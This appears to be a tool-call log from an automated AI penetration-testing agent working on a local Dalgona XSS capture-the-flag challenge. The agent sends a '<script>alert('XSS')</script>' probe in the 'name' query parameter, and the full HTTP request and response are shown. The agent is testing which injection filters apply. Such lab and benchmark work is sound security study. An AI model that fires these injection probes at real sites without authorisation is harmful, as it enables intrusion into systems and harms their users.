# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: tool-call-2a4889af6c10685c3a7f2598
- **Identifier**: p2_script_rule

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 4096
max-requests: 100
method: GET
query:
    name: <script>alert('XSS')</script>
redirect-times: 3
runtime_id: efd6d83b-cb47-4720-9689-c7840e530cb0
timeout: 10
url: http://127.0.0.1:33087/page
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 926,
  "duration_ms": 219,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:33087/page
[info] request packet (227 bytes):
GET /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E HTTP/1.1
Host: 127.0.0.1:33087
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] response: HTTP/1.0 200 OK (body size: 926)
[info] response packet (1081 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:54:39 GMT
Content-Length: 926


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_triangle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

[info] [form-endpoint hint] This response contains an HTML <form> / form-submit JS. The likely login/form fields are: [name]. Such form endpoints usually expect application/x-www-form-urlencoded (use post-params), NOT a JSON body — even when the API response is JSON. Verify the real encoding (e.g. via the page's JS) before sending.


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-taskf1fd26ba-abed-4081-bde3-6bd44cb3cc4e_注入点定位与过滤规则判定/tool_calls/4_do_http_request_p2_script_rule/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-taskf1fd26ba-abed-4081-bde3-6bd44cb3cc4e_注入点定位与过滤规则判定/tool_calls/4_do_http_request_p2_script_rule/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-taskf1fd26ba-abed-4081-bde3-6bd44cb3cc4e_注入点定位与过滤规则判定/tool_calls/4_do_http_request_p2_script_rule/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-taskf1fd26ba-abed-4081-bde3-6bd44cb3cc4e_注入点定位与过滤规则判定/tool_calls/4_do_http_request_p2_script_rule/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-taskf1fd26ba-abed-4081-bde3-6bd44cb3cc4e_注入点定位与过滤规则判定/tool_calls/4_do_http_request_p2_script_rule/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-taskf1fd26ba-abed-4081-bde3-6bd44cb3cc4e_注入点定位与过滤规则判定/tool_calls/4_do_http_request_p2_script_rule/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-taskf1fd26ba-abed-4081-bde3-6bd44cb3cc4e_注入点定位与过滤规则判定/tool_calls/4_do_http_request_p2_script_rule/manifest.json)
